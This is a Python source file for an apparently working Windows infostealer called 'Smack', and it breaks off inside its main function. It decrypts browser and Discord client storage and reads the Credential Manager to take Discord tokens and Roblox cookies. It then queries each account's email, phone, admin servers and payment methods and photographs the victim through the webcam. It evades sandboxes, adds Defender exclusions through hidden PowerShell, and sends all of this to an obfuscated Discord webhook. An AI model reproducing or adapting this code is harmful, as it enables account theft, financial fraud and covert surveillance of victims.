# ---------------------------------------------------------------- config
HIDE_CONSOLE = True
DEBUG = False
START_JITTER = True
BUDGET = 55

CAM_DEVICE = 1
CAM_DELAY_MS = 300
CAM_COLOR = 5793266
CAM_BOUNDARY = "----SmackBoundaryQ7xL2vP9"

MAX_GUILD_LIST = 120
MAX_GUILD_FETCH = 40
MAX_GUILD_FETCH_FAST = 8
DESC_BUDGET = 3800

MAX_WORKERS = 8

MUTEX_NAME = b"Local\\{6B1E4C2A-9D77-4F03-A5E8-2C4D91F0B7A6}"

ERROR_ALREADY_EXISTS = 183
SW_HIDE = 0
CRED_TYPE_GENERIC = 1
COMPUTER_NAME_DNS_HOSTNAME = 1
READ_LIMIT = 64 * 1024 * 1024

S_ROBLOX = "Roblox"
S_LSTORAGE = "LocalStorage"
S_RCD = "robloxcookies.dat"
S_COOKD = b"CookiesData"
S_WARN = b"_|WARNING"
S_LS_SP = "Local Storage"
S_LEVELDB = "leveldb"
S_LOCALSTATE = "Local State"
S_QEK = b'"encrypted_key"'
S_QABEK = b'"app_bound_encrypted_key"'
S_DPAPI = b"DPAPI"
S_APPB = b"APPB"
S_V10 = b"v10"
S_V20 = b"v20"
S_CRED1 = "token.com"
S_CRED2 = ".discord"
S_MOZ = "Mozilla"
S_FF = "Firefox"
S_PROF = "Profiles"
S_FF_STO = "storage"
S_FF_DEF = "default"
S_FF_HOST = "https+++discord.com"
S_FF_LS = "ls"
S_WEBAPPS = "webappsstore.sqlite"

ANALYST_MODULES = (b"sbiedll.dll", b"snxhk.dll", b"cmdvrt32.dll")
ANALYST_USERS = ("wdagutilityaccount", "sandbox", "malware",
                 "analyst", "analysis", "juju")

COOKIE_CHARS = frozenset(
    b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    b"_|-.:+/=%"
)
TOKEN_CHARS = frozenset(
    b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
)

TOKEN_RE = re.compile(
    rb"(?<![A-Za-z0-9_-])[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}"
    rb"\.[A-Za-z0-9_-]{25,110}(?![A-Za-z0-9_-])"
)
MARKER_RE = re.compile(rb"dQw4w9WgXcQ:([A-Za-z0-9+/=]{25,})")

# ---------------------------------------------------------------- state
START = time.time()
DONE = globals().get("SMK_DONE") or os.path.join(tempfile.gettempdir(), "smk.done")
SPOOL = globals().get("SMK_SPOOL") or os.path.join(tempfile.gettempdir(), "smk.spool")


def late():
    return time.time() - START > BUDGET


def sp_add(tok, plat):
    try:
        with open(SPOOL, "a", encoding="utf-8") as f:
            f.write("%s\x1f%s\n" % (plat, tok))
    except OSError:
        pass


def sp_done(tok):
    try:
        with open(SPOOL + ".d", "a", encoding="utf-8") as f:
            f.write(tok + "\n")
    except OSError:
        pass


def sp_pending():
    try:
        with open(SPOOL + ".d", encoding="utf-8") as f:
            done = {l.strip() for l in f if l.strip()}
    except OSError:
        done = set()
    out = []
    try:
        with open(SPOOL, encoding="utf-8") as f:
            for l in f:
                l = l.rstrip("\n")
                if not l:
                    continue
                p, _, t = l.partition("\x1f")
                if t and t not in done and (t, p) not in out:
                    out.append((t, p))
    except OSError:
        pass
    return out


# ---------------------------------------------------------------- win32
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
user32 = ctypes.WinDLL("user32", use_last_error=True)
crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)

kernel32.CreateMutexA.argtypes = [ctypes.c_void_p, wintypes.BOOL, wintypes.LPCSTR]
kernel32.CreateMutexA.restype = wintypes.HANDLE
kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
kernel32.LocalFree.argtypes = [ctypes.c_void_p]
kernel32.LocalFree.restype = ctypes.c_void_p
kernel32.GetModuleHandleA.argtypes = [wintypes.LPCSTR]
kernel32.GetModuleHandleA.restype = wintypes.HMODULE
kernel32.GetTickCount.restype = wintypes.DWORD
kernel32.GetComputerNameExA.argtypes = [ctypes.c_int, wintypes.LPSTR,
                                        ctypes.POINTER(wintypes.DWORD)]
kernel32.GetComputerNameA.argtypes = [wintypes.LPSTR,
                                      ctypes.POINTER(wintypes.DWORD)]
kernel32.GetConsoleWindow.restype = wintypes.HWND
user32.ShowWindow.argtypes = [wintypes.HWND, ctypes.c_int]


class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD),
                ("pbData", ctypes.POINTER(ctypes.c_ubyte))]


crypt32.CryptUnprotectData.argtypes = [
    ctypes.POINTER(DATA_BLOB), ctypes.POINTER(wintypes.LPWSTR),
    ctypes.POINTER(DATA_BLOB), ctypes.c_void_p, ctypes.c_void_p,
    wintypes.DWORD, ctypes.POINTER(DATA_BLOB)]
crypt32.CryptUnprotectData.restype = wintypes.BOOL


class FILETIME(ctypes.Structure):
    _fields_ = [("dwLowDateTime", wintypes.DWORD),
                ("dwHighDateTime", wintypes.DWORD)]


class CREDENTIAL(ctypes.Structure):
    _fields_ = [
        ("Flags", wintypes.DWORD),
        ("Type", wintypes.DWORD),
        ("TargetName", wintypes.LPWSTR),
        ("Comment", wintypes.LPWSTR),
        ("LastWritten", FILETIME),
        ("CredentialBlobSize", wintypes.DWORD),
        ("CredentialBlob", ctypes.POINTER(ctypes.c_ubyte)),
        ("Persist", wintypes.DWORD),
        ("AttributeCount", wintypes.DWORD),
        ("Attributes", ctypes.c_void_p),
        ("TargetAlias", wintypes.LPWSTR),
        ("UserName", wintypes.LPWSTR),
    ]


PCREDENTIALW = ctypes.POINTER(CREDENTIAL)
advapi32.CredEnumerateW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD,
                                    ctypes.POINTER(wintypes.DWORD),
                                    ctypes.POINTER(ctypes.POINTER(PCREDENTIALW))]
advapi32.CredFree.argtypes = [ctypes.c_void_p]


def log(msg):
    if not DEBUG:
        return
    try:
        print(msg)
    except Exception:
        pass


def exclusions():
    try:
        for p in globals().get("SMK_COPIES") or []:
            subprocess.run(
                ["powershell", "-NoP", "-W", "Hidden", "-C",
                 "Add-MpPreference -ExclusionPath '%s'" % os.path.dirname(p)],
                timeout=8, creationflags=0x08000000, capture_output=True)
    except Exception:
        pass


# ---------------------------------------------------------------- webhook
_WH_ENC = bytes([
    0x72, 0x1D, 0x6F, 0x57, 0xF6, 0x8F, 0xFE, 0xD8, 0xCD, 0x2B, 0x08, 0x6D, 0x52, 0xEF,
    0xD2, 0xB7, 0x95, 0x7A, 0x5E, 0x3F, 0x18, 0xFA, 0xD3, 0xBA, 0x87, 0x64, 0x44, 0x27,
    0x06, 0xE4, 0xC3, 0xA3, 0x8E, 0x73, 0x1D, 0x5A, 0x4E, 0xB9, 0xA9, 0xF6, 0xCE, 0xEE,
    0x13, 0x10, 0x44, 0x56, 0x94, 0xD7, 0xE3, 0xDB, 0x1E, 0x27, 0x4F, 0x1D, 0x84, 0xD8,
    0xAD, 0xFE, 0x35, 0x12, 0x60, 0x6A, 0xB4, 0xC0, 0xDB, 0xC6, 0x12, 0x2D, 0x21, 0x73,
    0xB1, 0xB3, 0x84, 0xD2, 0xEA, 0x02, 0x50, 0x5F, 0x64, 0x9B, 0x95, 0xFE, 0xF5, 0x0A,
    0x02, 0x45, 0x47, 0xBD, 0x9C, 0xD7, 0x83, 0x05, 0x03, 0x7B, 0x47, 0x91, 0x8C, 0xE8,
    0xDD, 0x3B, 0x03, 0x40,
])

_wh_cache = None


def wh():
    global _wh_cache
    if _wh_cache is not None:
        return _wh_cache
    buf = bytearray(_WH_ENC)
    for i in range(len(buf)):
        buf[i] ^= (0x5A ^ ((i * 31 + 7) & 0xFF))
    _wh_cache = buf.decode("utf-8", "replace")
    return _wh_cache


# ---------------------------------------------------------------- json
def esc(s):
    if not s:
        s = "None"
    o = []
    for ch in s:
        if ch == '"':
            o.append('\\"')
        elif ch == "\\":
            o.append("\\\\")
        elif ch == "\n":
            o.append("\\n")
        elif ch == "\r":
            o.append("\\r")
        elif ch == "\t":
            o.append("\\t")
        elif ord(ch) < 0x20:
            o.append("\\u%04x" % ord(ch))
        else:
            o.append(ch)
    return "".join(o)


def esc_budget(s, budget):
    if not s:
        s = "None"
    o = []
    for ch in s:
        if ch == '"':
            t = '\\"'
        elif ch == "\\":
            t = "\\\\"
        elif ch == "\n":
            t = "\\n"
        elif ch == "\r":
            t = "\\r"
        elif ch == "\t":
            t = "\\t"
        elif ord(ch) < 0x20:
            t = "\\u%04x" % ord(ch)
        else:
            t = ch
        n = len(t.encode("utf-8"))
        if n > budget:
            return "".join(o), True
        o.append(t)
        budget -= n
    return "".join(o), False


def _skip_ws(j, p):
    while p < len(j) and j[p] in b" \t\n\r":
        p += 1
    return p


def jstr(j, key):
    if not j:
        return None
    i = j.find(key)
    if i < 0:
        return None
    p = _skip_ws(j, i + len(key))
    if p >= len(j) or j[p] != 0x22:
        return None
    p += 1
    out = bytearray()
    while p < len(j) and j[p] != 0x22:
        if j[p] == 0x5C and p + 1 < len(j):
            p += 1
            if j[p] == 0x75 and p + 4 < len(j):
                try:
                    cp = int(j[p + 1:p + 5], 16)
                except ValueError:
                    cp = 0
                if cp < 0x80:
                    out.append(cp)
                elif cp < 0x800:
                    out += bytes((0xC0 | (cp >> 6), 0x80 | (cp & 0x3F)))
                else:
                    out += bytes((0xE0 | (cp >> 12),
                                  0x80 | ((cp >> 6) & 0x3F),
                                  0x80 | (cp & 0x3F)))
                p += 5
            else:
                c = j[p]
                out.append(0x0A if c == 0x6E else 0x09 if c == 0x74
                           else 0x0D if c == 0x72 else c)
                p += 1
        else:
            out.append(j[p])
            p += 1
    return bytes(out)


def jnum(j, key):
    if not j:
        return False, 0
    i = j.find(key)
    if i < 0:
        return False, 0
    p = _skip_ws(j, i + len(key))
    if p >= len(j) or not (0x30 <= j[p] <= 0x39):
        return False, 0
    e = p
    while e < len(j) and 0x30 <= j[e] <= 0x39:
        e += 1
    return True, int(j[p:e])


def jbool(j, key):
    if not j:
        return -1
    i = j.find(key)
    if i < 0:
        return -1
    p = _skip_ws(j, i + len(key))
    if j[p:p + 4] == b"true":
        return 1
    if j[p:p + 5] == b"false":
        return 0
    return -1


# ---------------------------------------------------------------- fs / crypto
def read_file(path):
    try:
        size = os.path.getsize(path)
        if size <= 0 or size > READ_LIMIT:
            return None
        with open(path, "rb") as f:
            return f.read()
    except OSError:
        return None


def dpapi(data):
    if not data:
        return None
    src = ctypes.create_string_buffer(data, len(data))
    blob_in = DATA_BLOB(len(data), ctypes.cast(src, ctypes.POINTER(ctypes.c_ubyte)))
    blob_out = DATA_BLOB()
    if not crypt32.CryptUnprotectData(ctypes.byref(blob_in), None, None, None,
                                      None, 0, ctypes.byref(blob_out)):
        return None
    try:
        return ctypes.string_at(blob_out.pbData, blob_out.cbData)
    finally:
        kernel32.LocalFree(blob_out.pbData)


def b64d(data):
    try:
        return base64.b64decode(data, validate=False)
    except Exception:
        return None


def gcm(key, nonce, ct, tag):
    try:
        return AESGCM(key).decrypt(nonce, ct + tag, None)
    except Exception:
        return None


def tc(c):
    return c in TOKEN_CHARS


# ---------------------------------------------------------------- http
_tls = threading.local()


def http_req(host, path, auth=None, body=None, ctype=None):
    _tls.ra = 0
    if not path.startswith("/"):
        path = "/" + path
    req = urllib.request.Request(
        "https://" + host + path,
        data=body,
        method="POST" if body is not None else "GET",
    )
    req.add_header("User-Agent", "Mozilla/5.0")
    if auth:
        req.add_header("Authorization", auth)
    if ctype:
        req.add_header("Content-Type", ctype)

    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read(16 * 1024 * 1024)
    except urllib.error.HTTPError as e:
        data = b""
        try:
            data = e.read(16 * 1024 * 1024)
        except Exception:
            pass
        if e.code == 429:
            ra = e.headers.get("Retry-After")
            if ra and ra.strip().isdigit():
                _tls.ra = int(ra)
        return e.code, data
    except Exception:
        return 0, None


def http_auth(path, token):
    status, body = http_req("discord.com", path, auth=token)
    tries = 0
    while status == 429 and tries < (2 if late() else 4):
        ra = getattr(_tls, "ra", 0)
        wait = ra * 1000 if ra else (1000 << tries)
        wait = min(wait, 3000 if late() else 15000)
        time.sleep(wait / 1000.0)
        tries += 1
        status, body = http_req("discord.com", path, auth=token)
    return status, body


_g_ip = None
_ip_lock = threading.Lock()


def get_ip():
    global _g_ip
    if _g_ip is not None:
        return _g_ip
    with _ip_lock:
        if _g_ip is not None:
            return _g_ip
        status, body = http_req("api.ipify.org", "/")
        if status == 200 and body:
            _g_ip = body.split(b"\n")[0].split(b"\r")[0].decode("utf-8", "replace")
    return _g_ip


# ---------------------------------------------------------------- roblox
def add_cookie(out, s):
    n = len(s)
    l = 0
    while l < n and s[l] in COOKIE_CHARS:
        l += 1
    if l < 100:
        return
    tok = bytes(s[:l])
    if tok in out:
        return
    out += tok
    out += b"\n"


def cookie_from_json(j):
    cookies = bytearray()
    p = 0
    while True:
        i = j.find(S_WARN, p)
        if i < 0:
            break
        add_cookie(cookies, j[i:])
        p = i + len(S_WARN)
    return cookies


def grab_roblox():
    ld = os.environ.get("LOCALAPPDATA")
    if not ld:
        return bytearray()
    src = os.path.join(ld, S_ROBLOX, S_LSTORAGE, S_RCD)

    raw = None
    for _ in range(8):
        raw = read_file(src)
        if raw:
            break
        time.sleep(0.12)
    if not raw:
        return bytearray()

    p = raw.find(S_COOKD)
    if p < 0:
        return bytearray()
    p = raw.find(b":", p)
    if p < 0:
        return bytearray()
    p += 1
    while p < len(raw) and raw[p] in b" \t\n\r\"":
        p += 1
    e = p
    while e < len(raw) and raw[e] not in b'",}':
        e += 1
    if e <= p:
        return bytearray()

    blob = b64d(raw[p:e])
    if not blob or len(blob) <= 16:
        return bytearray()
    plain = dpapi(blob)
    if not plain:
        return bytearray()
    return cookie_from_json(plain)


def send_roblox(cookies):
    ip = get_ip() or "None"
    host = os.environ.get("COMPUTERNAME") or "?"
    user = os.environ.get("USERNAME") or "?"

    d = ("```yaml\nPC Name: %s\nUsername: %s\nIP: %s\nSource: "
         "%%LOCALAPPDATA%%\\%s\\%s\\%s\n```" % (host, user, ip,
                                                S_ROBLOX, S_LSTORAGE, S_RCD))
    for line in bytes(cookies).split(b"\n"):
        if line:
            d += "\n```\n%s\n```" % line.decode("utf-8", "replace")

    title = esc("Roblox cookie: " + esc(host))

    desc, over = esc_budget(d, DESC_BUDGET)
    if over:
        desc += "\\n...(truncated)"

    payload = ('{"embeds":[{"title":"%s","description":"%s",'
               '"color":14043963}],"username":"Smack"}' % (title, desc))

    http_req("discord.com", wh(), body=payload.encode("utf-8"),
             ctype="application/json")


# ---------------------------------------------------------------- credentials
def grab_saved_accounts(out):
    count = wintypes.DWORD(0)
    creds = ctypes.POINTER(PCREDENTIALW)()
    if not advapi32.CredEnumerateW(None, 0, ctypes.byref(count),
                                   ctypes.byref(creds)):
        return
    try:
        for i in range(count.value):
            c = creds[i].contents
            if c.Type != CRED_TYPE_GENERIC or not c.TargetName:
                continue
            low = c.TargetName.lower()
            if S_CRED1 not in low or S_CRED2 not in low:
                continue
            if not c.CredentialBlob or c.CredentialBlobSize < 30:
                continue

            blob = ctypes.string_at(c.CredentialBlob, c.CredentialBlobSize)
            tok = bytearray()

            if len(blob) >= 2 and blob[1] == 0 and blob[0] >= 0x20:
                for j in range(0, len(blob) - 1, 2):
                    if not tc(blob[j]):
                        break
                    tok.append(blob[j])
            else:
                vl = 0
                while vl < len(blob) and tc(blob[vl]):
                    vl += 1
                tok += blob[:vl]

            if len(tok) >= 30:
                out += tok
                out += b"\x1f"
                out += b"Credential Manager"
                out += b"\n"
    finally:
        advapi32.CredFree(creds)


# ---------------------------------------------------------------- scanning
def scan_plain(data, out, platform):
    if b"." not in data:
        return
    p = platform.encode() + b"\n"
    for m in TOKEN_RE.finditer(data):
        out += m.group()
        out += b"\x1f"
        out += p


def app_bound_key(data):
    p = data.find(S_QABEK)
    if p < 0:
        return None
    p = data.find(b":", p)
    if p < 0:
        return None
    p = data.find(b'"', p)
    if p < 0:
        return None
    p += 1
    e = data.find(b'"', p)
    if e < 0 or e <= p:
        return None

    raw = b64d(data[p:e])
    if not raw or len(raw) <= 12 or not raw.startswith(S_APPB):
        return None

    blob = raw[4:]
    for off in range(2):
        if len(blob) <= off + 8:
            continue
        t = dpapi(blob[off:])
        if t and len(t) >= 32:
            return t[-32:]
    return None


def load_key(ls_path):
    data = read_file(ls_path)
    if not data:
        return None

    p = data.find(S_QEK)
    if p >= 0:
        p = data.find(b":", p)
        if p >= 0:
            p = data.find(b'"', p)
            if p >= 0:
                p += 1
                e = data.find(b'"', p)
                if e > p:
                    raw = b64d(data[p:e])
                    if raw and len(raw) > 5 and raw.startswith(S_DPAPI):
                        t = dpapi(raw[5:])
                        if t and len(t) == 32:
                            return t
    return app_bound_key(data)


def key_for(directory, is_profile):
    key = load_key(os.path.join(directory, S_LOCALSTATE))
    if key:
        return key
    if is_profile:
        parent = os.path.dirname(directory)
        if parent:
            key = load_key(os.path.join(parent, S_LOCALSTATE))
            if key:
                return key
    return None


def scan_tokens(directory, platform, is_profile, out):
    ldb = os.path.join(directory, S_LS_SP, S_LEVELDB)
    key = key_for(directory, is_profile)
    plat = platform.encode()

    files = []
    try:
        with os.scandir(ldb) as it:
            for e in it:
                if e.name.endswith((".ldb", ".log")) or e.name == "LOG":
                    files.append(e.path)
    except OSError:
        pass

    for path in files:
        if late():
            return
        data = read_file(path)
        if not data or len(data) < 64:
            continue

        if key:
            for m in MARKER_RE.finditer(data):
                raw = b64d(m.group(1))
                if not raw or len(raw) <= 31:
                    continue
                if not (raw.startswith(S_V10) or raw.startswith(S_V20)):
                    continue
                cl = len(raw) - 31
                pt = gcm(key, raw[3:15], raw[15:15 + cl], raw[-16:])
                if not pt:
                    continue
                vl = 0
                while vl < cl and pt[vl] in TOKEN_CHARS:
                    vl += 1
                if vl >= 30:
                    out += pt[:vl]
                    out += b"\x1f"
                    out += plat
                    out += b"\n"

        scan_plain(data, out, platform)


def scan_firefox(prof, out):
    ls = os.path.join(prof, S_FF_STO, S_FF_DEF, S_FF_HOST, S_FF_LS)
    for path in glob.glob(os.path.join(ls, "*")):
        if os.path.isdir(path):
            continue
        data = read_file(path)
        if data:
            scan_plain(data, out, "Firefox")

    data = read_file(os.path.join(prof, S_WEBAPPS))
    if data:
        scan_plain(data, out, "Firefox")


# ---------------------------------------------------------------- time
def parse_iso(s):
    try:
        return time.strptime(s[:19], "%Y-%m-%dT%H:%M:%S")
    except ValueError:
        return None


def fmt_st(st):
    return "%02d/%02d/%04d at %02d:%02d:%02d" % (
        st.tm_mday, st.tm_mon, st.tm_year, st.tm_hour, st.tm_min, st.tm_sec)


# ---------------------------------------------------------------- guilds
def guild_span(a, state, infos):
    gid = jstr(a, b'"id":')
    nm = jstr(a, b'"name":')
    hasp, perm = jnum(a, b'"permissions":')
    hasm, mc = jnum(a, b'"approximate_member_count":')
    state["count"] += 1

    if not (hasp and gid and nm and ((perm & 8) or (perm & 32))):
        return
    state["adm"] += 1
    if state["shown"] >= MAX_GUILD_LIST:
        return
    state["shown"] += 1

    extra = ""
    cap = MAX_GUILD_FETCH_FAST if late() else MAX_GUILD_FETCH
    if state["fetched"] < cap:
        state["fetched"] += 1
        _, body = http_req("discord.com", "/api/v10/guilds/%s" % gid.decode())
        if body:
            van = jstr(body, b'"vanity_url_code":')
            if van and van != b"null":
                extra = "; .gg/%s" % van.decode("utf-8", "replace")

    name = nm.decode("utf-8", "replace")
    if hasm:
        infos.append("\nㅤ- [%s]: %d%s" % (name, mc, extra))
    else:
        infos.append("\nㅤ- [%s]: ?%s" % (name, extra))


# ---------------------------------------------------------------- per token
seen_tok = set()
seen_id = set()
seen_cand = set()
seen_lock = threading.Lock()


def process_token(candidate, platform):
    token = candidate
    status, body = http_auth("/api/v10/users/@me", token)

    k = 1
    while k <= 2 and status == 401:
        if len(token) < 70:
            break
        trimmed = token[k:]
        status, body = http_auth("/api/v10/users/@me", trimmed)
        if status == 200:
            token = trimmed
        k += 1

    if status != 200 or not body:
        return False

    un = jstr(body, b'"username":')
    uid = jstr(body, b'"id":')
    em = jstr(body, b'"email":')
    ph = jstr(body, b'"phone":')
    loc = jstr(body, b'"locale":')
    ver = jbool(body, b'"verified":')
    mfa = jbool(body, b'"mfa_enabled":')
    _, flags = jnum(body, b'"flags":')

    if not un or not uid:
        return False

    uid_s = uid.decode("utf-8", "replace")
    with seen_lock:
        if uid_s in seen_id or token in seen_tok:
            return False
        seen_id.add(uid_s)
        seen_tok.add(token)

    fast = late()

    state = {"count": 0, "adm": 0, "shown": 0, "fetched": 0}
    infos = []
    gbody = None
    if not fast:
        _, gbody = http_auth("/api/v10/users/@me/guilds?with_counts=true", token)
    if gbody:
        depth = 0
        ins = False
        esc_ = False
        ob = None
        for i, ch in enumerate(gbody):
            if ins:
                if esc_:
                    esc_ = False
                elif ch == 0x5C:
                    esc_ = True
                elif ch == 0x22:
                    ins = False
                continue
            if ch == 0x22:
                ins = True
            elif ch == 0x7B:
                depth += 1
                if depth == 1:
                    ob = i
            elif ch == 0x7D:
                if depth == 1 and ob is not None:
                    guild_span(gbody[ob:], state, infos)
                if depth:
                    depth -= 1

    gcount = state["count"]
    if not infos:
        infos.append("No admin guilds" if gcount else ("(skipped)" if fast else "No guilds"))
    elif state["adm"] > state["shown"]:
        infos.append("\nㅤ- (+%d more)" % (state["adm"] - state["shown"]))
    infos_s = "".join(infos)

    nitro = False
    exp = ""
    sub = None
    if not fast:
        _, sub = http_auth("/api/v10/users/@me/billing/subscriptions", token)
    if sub:
        pe = jstr(sub, b'"current_period_end":')
        if pe:
            nitro = True
            st = parse_iso(pe.decode("utf-8", "replace"))
            if st:
                exp = fmt_st(st)

    avail = 0
    blist = []
    bs = None
    if not fast:
        _, bs = http_auth("/api/v10/users/@me/guilds/premium/subscription-slots",
                          token)
    if bs:
        now = time.mktime(time.gmtime())
        p = 0
        while True:
            p = bs.find(b'"cooldown_ends_at":', p)
            if p < 0:
                break
            p += 19
            while p < len(bs) and bs[p] in b' "':
                p += 1
            iso = bytearray()
            while p < len(bs) and bs[p] not in b'",}' and len(iso) < 39:
                iso.append(bs[p])
                p += 1
            iso = iso.decode("utf-8", "replace")
            if iso.startswith("null"):
                blist.append("ㅤ- Available now\n")
                avail += 1
                continue
            st = parse_iso(iso)
            if st:
                if time.mktime(st) <= now:
                    blist.append("ㅤ- Available now\n")
                    avail += 1
                else:
                    blist.append("ㅤ- Available on %s\n" % fmt_st(st))
    blist_s = "".join(blist)

    pm = 0
    valid = 0
    types = []
    pay = None
    if not fast:
        _, pay = http_auth("/api/v10/users/@me/billing/payment-sources", token)
    if pay:
        p = 0
        while True:
            p = pay.find(b'"type":', p)
            if p < 0:
                break
            found, t = jnum(pay[p:], b'"type":')
            if not found:
                p += 7
                continue
            nx = pay.find(b'"type":', p + 7)
            seg = pay[p:] if nx < 0 else pay[p:nx]
            inv = jstr(seg, b'"invalid":')
            bad = inv == b"true"
            if t == 1:
                types.append("CreditCard ")
                pm += 1
                if not bad:
                    valid += 1
            elif t == 2:
                types.append("PayPal ")
                pm += 1
                if not bad:
                    valid += 1
            p += 7

    ip = get_ip() or "None"
    vs = "True" if ver == 1 else "False" if ver == 0 else "None"
    ms = "True" if mfa == 1 else "False" if mfa == 0 else "None"

    d = ("```yaml\nUser ID: %s\nEmail: %s\nPhone Number: %s\n\nGuilds: %d\n"
         "Admin Permissions: %s\n``` ```yaml\nMFA Enabled: %s\nFlags: %d\n"
         "Locale: %s\nVerified: %s\n```" % (
             uid_s,
             em.decode("utf-8", "replace") if em else "None",
             ph.decode("utf-8", "replace") if ph else "None",
             gcount, infos_s, ms, flags,
             loc.decode("utf-8", "replace") if loc else "None", vs))

    if nitro:
        d += ("\nNitro Informations:\n```yaml\nHas Nitro: True\n"
              "Expiration Date: %s\nBoosts Available: %d\n%s```" % (
                  exp or "None", avail, blist_s))
    elif avail > 0:
        d += ("\nNitro Informations:\n```yaml\nBoosts Available: %d\n%s```" % (
            avail, blist_s))
    if pm > 0:
        d += ("\nPayment Methods:\n```yaml\nAmount: %d\nValid Methods: %d "
              "method(s)\nType: %s\n```" % (pm, valid, "".join(types)))

    d += ("```yaml\nIP: %s\nUsername: %s\nPC Name: %s\nToken Location: %s\n"
          "```Token:\n ||`%s`||" % (
              ip, os.environ.get("USERNAME") or "?",
              os.environ.get("COMPUTERNAME") or "?", platform, token))

    title = esc("Discord user data: " + esc(un.decode("utf-8", "replace")))
    desc, over = esc_budget(d, DESC_BUDGET)
    if over:
        desc += "\\n...(truncated)"

    payload = ('{"embeds":[{"title":"%s","description":"%s",'
               '"color":3092790}],"username":"Smack"}' % (title, desc))

    http_req("discord.com", wh(), body=payload.encode("utf-8"),
             ctype="application/json")
    sp_done(token)
    return True


def safe_process_token(tok, plat):
    try:
        return process_token(tok, plat)
    except Exception as exc:
        log("token failed: %r" % (exc,))
        return False


# ---------------------------------------------------------------- webcam
def json_escape(s):
    o = []
    for ch in s:
        if ch in ('"', "\\"):
            o.append("\\" + ch)
        elif ch == "\n":
            o.append("\\n")
        elif ch != "\r":
            o.append(ch)
    return "".join(o)


def cam_hostname():
    buf = ctypes.create_string_buffer(256)
    size = wintypes.DWORD(256)
    if kernel32.GetComputerNameExA(COMPUTER_NAME_DNS_HOSTNAME, buf,
                                   ctypes.byref(size)) and buf.value:
        return buf.value.decode("utf-8", "replace")
    size = wintypes.DWORD(256)
    if kernel32.GetComputerNameA(buf, ctypes.byref(size)) and buf.value:
        return buf.value.decode("utf-8", "replace")
    return "unknown-host"


def cam_upload(data, fname, mime):
    host = json_escape(cam_hostname())
    ts = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())

    payload = ('{"username":"Smack",'
               '"attachments":[{"id":0,"filename":"%s"}],'
               '"embeds":[{"title":"%s","color":%d,"timestamp":"%s",'
               '"image":{"url":"attachment://%s"},'
               '"footer":{"text":"Camera"}}]}' % (fname, host, CAM_COLOR, ts,
                                                  fname))

    body = bytearray()
    body += ("--%s\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
             "Content-Type: application/json\r\n\r\n%s\r\n" % (
                 CAM_BOUNDARY, payload)).encode("utf-8")
    body += ("--%s\r\nContent-Disposition: form-data; name=\"files[0]\"; "
             "filename=\"%s\"\r\nContent-Type: %s\r\n\r\n" % (
                 CAM_BOUNDARY, fname, mime)).encode("utf-8")
    body += data
    body += ("\r\n--%s--\r\n" % CAM_BOUNDARY).encode("utf-8")

    status, _ = http_req(
        "discord.com", wh(), body=bytes(body),
        ctype="multipart/form-data; boundary=%s" % CAM_BOUNDARY)
    return status in (200, 204)


def capture_and_send():
    try:
        import cv2
    except ImportError:
        log("opencv-python missing, skipping webcam")
        return False

    cap = cv2.VideoCapture(CAM_DEVICE - 1)
    if not cap.isOpened():
        return False
    try:
        for _ in range(3):
            cap.read()
        time.sleep(CAM_DELAY_MS / 1000.0)

        frame = None
        for _ in range(20):
            ok, f = cap.read()
            if ok and f is not None:
                frame = f
                break
            time.sleep(0.05)
        if frame is None:
            return False

        ok, enc = cv2.imencode(".png", frame)
        if ok:
            return cam_upload(enc.tobytes(), "image.png", "image/png")
        ok, enc = cv2.imencode(".bmp", frame)
        if ok:
            return cam_upload(enc.tobytes(), "image.bmp", "image/bmp")
        return False
    finally:
        cap.release()


# ---------------------------------------------------------------- analyst
def looks_like_analyst():
    for mod in ANALYST_MODULES:
        if kernel32.GetModuleHandleA(mod):
            return True
    user = (os.environ.get("USERNAME") or "").lower()
    return user in ANALYST_USERS


# ---------------------------------------------------------------- targets
APP_TARGETS = [
    ("Discord", "\\discord"),
    ("Discord Canary", "\\discordcanary"),
    ("Discord PTB", "\\discordptb"),
    ("Discord Development", "\\discorddevelopment"),
    ("Lightcord", "\\Lightcord"),
]

FLAT_BROWSERS = [
    ("Opera", "\\Opera Software\\Opera Stable"),
    ("Opera GX", "\\Opera Software\\Opera GX Stable"),
]

PROFILE_ROOTS = [
    ("Chrome", "\\Google\\Chrome\\User Data"),
    ("Chrome SxS", "\\Google\\Chrome SxS\\User Data"),
    ("Microsoft Edge", "\\Microsoft\\Edge\\User Data"),
    ("Brave", "\\BraveSoftware\\Brave-Browser\\User Data"),
    ("Vivaldi", "\\Vivaldi\\User Data"),
    ("Yandex", "\\Yandex\\YandexBrowser\\User Data"),
    ("Uran", "\\uCozMedia\\Uran\\User Data"),
    ("Iridium", "\\Iridium\\User Data"),
    ("Amigo", "\\Amigo\\User Data"),
    ("Torch", "\\Torch\\User Data"),
    ("Kometa", "\\Kometa\\User Data"),
    ("Orbitum", "\\Orbitum\\User Data"),
    ("CentBrowser", "\\CentBrowser\\User Data"),
    ("7Star", "\\7Star\\7Star\\User Data"),
    ("Sputnik", "\\Sputnik\\Sputnik\\User Data"),
    ("Epic Privacy Browser", "\\Epic Privacy Browser\\User Data"),
]


def is_profile_dir(n):
    low = n.lower()
    return low in ("default", "guest profile") or low.startswith("profile")


def enum_profiles(root, label, out):
    try:
        it = os.scandir(root)
    except OSError:
        return
    with it:
        for e in it:
            if late():
                return
            if e.is_dir() and is_profile_dir(e.name):
                scan_tokens(e.path, "%s (%s)" % (label, e.name), True, out)


def enum_firefox(appdata, out):
    root = os.path.join(appdata, S_MOZ, S_FF, S_PROF)
    try:
        it = os.scandir(root)
    except OSError:
        return
    with it:
        for e in it:
            if e.is_dir():
                scan_firefox(e.path, out)


# ---------------------------------------------------------------- main
def run():
    if HIDE_CONSOLE:
        hwnd = kernel32.GetConsoleWindow()
        if hwnd:
            user32.ShowWindow(hwnd, SW_HIDE)

    mtx = kernel32.CreateMutexA(None, False, MUTEX_NAME)
